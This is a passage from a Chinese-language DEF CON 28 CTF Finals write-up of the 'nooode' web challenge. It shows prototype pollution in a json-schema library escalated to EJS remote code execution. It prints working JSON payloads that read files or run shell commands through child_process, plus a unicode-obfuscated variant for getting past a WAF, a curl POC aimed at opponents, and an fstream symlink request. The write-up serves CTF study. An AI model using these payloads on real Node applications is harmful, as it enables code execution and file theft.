//path = "__proto__"
```

所以当再次在这里进行赋值的时候，`instance`此时指向`Function.prototype`，参数 i 为 `path`，即被 `propDef['default']` 修改成了`/flag`，至此完成了原型链污染

```
//instance = prototype
//objTypeDef = {"path": {"default": "/flag"}}
for(var i in objTypeDef){
  if(objTypeDef.hasOwnProperty(i)){
    var value = instance[i];
    // skip _not_ specified properties
    if (value === undefined && options.existingOnly) continue;
    var propDef = objTypeDef[i];
    // set default
    //i = path
    //value = undefined
    //propDef = {"default": "/flag"}
    if(value === undefined && propDef["default"]){
    	value = instance[i] = propDef["default"];
    }
    if(options.coerce && i in instance){
    	value = instance[i] = options.coerce(value, propDef);
    }
    checkProp(value,propDef,path,i);
		//value = "/flag"
    //propDef = {"default": "/flag"}
    //path = "__proto__"
    //i = "path"
  }
}
```

整个过程这里写的比较简单，不过只要简单 debug 就可以弄明白整个流程，并不算很难。污染了 `path` 之后，就可以跟前面的一样，直接通过`fs.readFileSync(p.path).toString()`来拿 flag 了。

当然还可以污染 express ejs

```json
{"$schema":{"type":"object","properties":{"__proto__":{"type":"object","properties":{"outputFunctionName":{"type":"string","default":"x;return eval(\"process.mainModule.require('fs').readFileSync('/fl'+'ag').toString('base64')\");//x"},"path":{"type":"string","default":"/foo"}}}}}}
```

因为如果要污染 ejs 的话需要用到`res.render`，而在 app.js 中我们可以看到有一个错误处理的地方使用到了`res.render`

```
app.set("view engine", "ejs");
//...
// error handler
app.use(function(err, req, res, next) {
  // set locals, only providing error in development
  res.locals.message = err.message;
  res.locals.error = req.app.get("env") === "development" ? err: {};

  // render the error page
  res.status(err.status || 500);
  res.render("error");
});
```

所以我们需要一个报错来触发这个`res.render`，而我们传入的`"path":{"type":"string","default":"/foo"}`就起到了污染之前的 path 让 nodejs 读取到了一个不存在的文件引起报错，进而进入错误处理来实现 ejs 的命令执行。

所以之前对于 flat 的原型链污染也可以根据同样的原理进行 RCE ：

```json
{"__proto__.outputFunctionName": "a=1;process.mainModule.require('child_process').exec('touch /tmp/b')//","__proto__.path": "/foo"}
```

还有一些改变就是利用编码来绕过一些 waf 关键字：

```json
{"$schema":{"type":"object","properties":{"__proto__":{"type":"object","properties":{"outputFunctionName":{"type":"string","default":"x;return eval(`\\u0070\\u0072\\u006f\\u0063\\u0065\\u0073\\u0073\\u002e\\u006d\\u0061\\u0069\\u006e\\u004d\\u006f\\u0064\\u0075\\u006c\\u0065\\u002e\\u0072\\u0065\\u0071\\u0075\\u0069\\u0072\\u0065\\u0028\\u0060\\u0066\\u0073\\u0060\\u0029\\u002e\\u0072\\u0065\\u0061\\u0064\\u0046\\u0069\\u006c\\u0065\\u0053\\u0079\\u006e\\u0063\\u0028\\u0060\\u002f\\u0066\\u006c\\u0060\\u002b\\u0060\\u0061\\u0067\\u0060\\u0029\\u002e\\u0074\\u006f\\u0053\\u0074\\u0072\\u0069\\u006e\\u0067\\u0028\\u0060\\u0062\\u0061\\u0073\\u0065\\u0036\\u0034\\u0060\\u0029`);//x"},"path":{"type":"string","default":"/foo"}}}}}}
```

赛后跟 /bin/tw 的选手交流了一下，他们的 payload 到后面仍然可以打好几个队，于是去要了一份 POC ，如下，也是大概类似的一个写法：

```bash
curl http://10.13.37.$i:14017/config/validated/json-schema/validate -H 'content-type: application/json' --data '{"$schema":{"type":"object","properties":{"__proto__":{"type":"object","properties":{"outputFunctionName":{"type":"string","default":"x;var buf = Buffer.alloc(128);var fs = process.mainModule.require(`fs`);var fd=fs.openSync(`/fl`+`ag`);fs.readSync(fd, buf, 0, 128);fs.closeSync(fd);return buf.toString();//x"},"path":{"type":"string","default":"/foo"}}}}}}'
```

### fstream

还有一个是我们队大师傅找的

```
POST /config/validated/fstream/Writer HTTP/1.1
Host: zedd.vv:4017
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:81.0) Gecko/20100101 Firefox/81.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Connection: close
Upgrade-Insecure-Requests: 1
Content-Type: application/json
Content-Length: 77

{"type":"SymbolicLink","linkpath":"/flag","path":"public/stylesheets/11.png"}
```

这个也没什么好分析的，文档看一看：https://github.com/npm/fstream 就好了，这里当时我们貌似还捣鼓了一会 json 传参啥的，但是后来试了一下`application/x-www-form-urlencoded` 也可以

## Conclusion

### About The Web

这次 Web 当时比赛我们也都在吐槽，因为这个 Web 题当时觉得并不是很好，简直就直接给了一个后门，而且确实整个比赛弄起来不仅是 Web 这个后门似的洞，还有其他题目听其他大师傅吐槽也都是找后门的题目。

后面看了出题人相关的讲述，讲述视频地址：[nooode DEF CON 28 CTF Challenge w/ Guest kaptain | CTF Radiooo 003](https://www.youtube.com/watch?v=g2BDz6yHcbo) ，后来觉得吧，确实也还过得去，这个题目增加了一些多元化的设计，因为引入了很多 lib ，所以有很多姿势可以去尝试，可以去挖，比赛途中那次重置应该也就是加强了 checker ，也看得出 OOO 在这方面还是尽力了。（如果你删掉题目给的 node_modules ，然后重新 install 的话，会发现官方给的多出一个 vm2 ，当时我们就在想难不成还可能是 vm2 逃逸？但是后面找了一会没找到就放弃了这条路。（（因为我们当时想万一 OOO 还别有用心地再放一个后门在 node_modules 呢？毕竟 Backdooor CTF

这次虽然简单，但是确实也让我增加了一些对于如何设计 AWD Web 题目的思考，包括 @Zach Wade 也有类似的想法:

> ​ Although I might sound frustrated by this, I think it’s actually an example of really good A/D problem design. Even though the application was straightforward, it presented a variety of options for exploitation.

### Something Else

还有一些比较有意思的事就是，A0E 的同学说，我们队的大师傅手绕 A0E 如果再多打一轮，那么这次的结果就不一样了，也因为这个保证了与 PPP 高出的两分的差距。（这难道不值得一顿饭吗？

根据一些现有的报道，以及向一些 A0E 的同学考证一些问题，比如他们真的是很早就准备了吗？真的有对每个人分特性，每个人擅长什么吗等等问题，都得到了肯定的回答，不得不佩服 A0E 的团队管理协作能力 orz 而且根据他们结束当天的合照来看估计也得有50多人左右吧。（据说 Samurai 参赛人数达到了恐怖的150人

虽然 PPP 表示自己 “Since DEF CON CTF is such an important competition for us, we traditionally spend the month leading up to it in preparation and organization. This year, we did not.” ，但是也展示出了一如既往对 DEFCON 的统治力。

自己在比赛的时候由于自身能力较差以及第一次跟大师傅们配合，当时比赛配合得不是相当的好，可能导致了一些失分，如果以后还有机会，希望自己提升能力的同时，也能尽量提高一些合作的能力。

总的来说，泡面、外卖很好吃，公司办公椅很舒服，“网管”运维选手非常给力，大师傅们都非常非常的厉害。今年对一开始的 KOH 以及最后的 Web 做了一点点微小的贡献，如果以后有机会的话希望能做到更大的贡献叭！

再次恭喜 A*0*E 拿到 DEFCON 28 CTF Final 冠军！

# Others Notes

PPP – Zach Wade 的回顾： [Kernel Panic: A DEF CON 2020 Retrospective](https://dttw.tech/posts/Skww4fzGP)

r3kapig – Y1ng 的回顾：[DEFCON 28 CTF Final Safe Mode参赛记录](https://www.gem-love.com/ctf/2558.html)
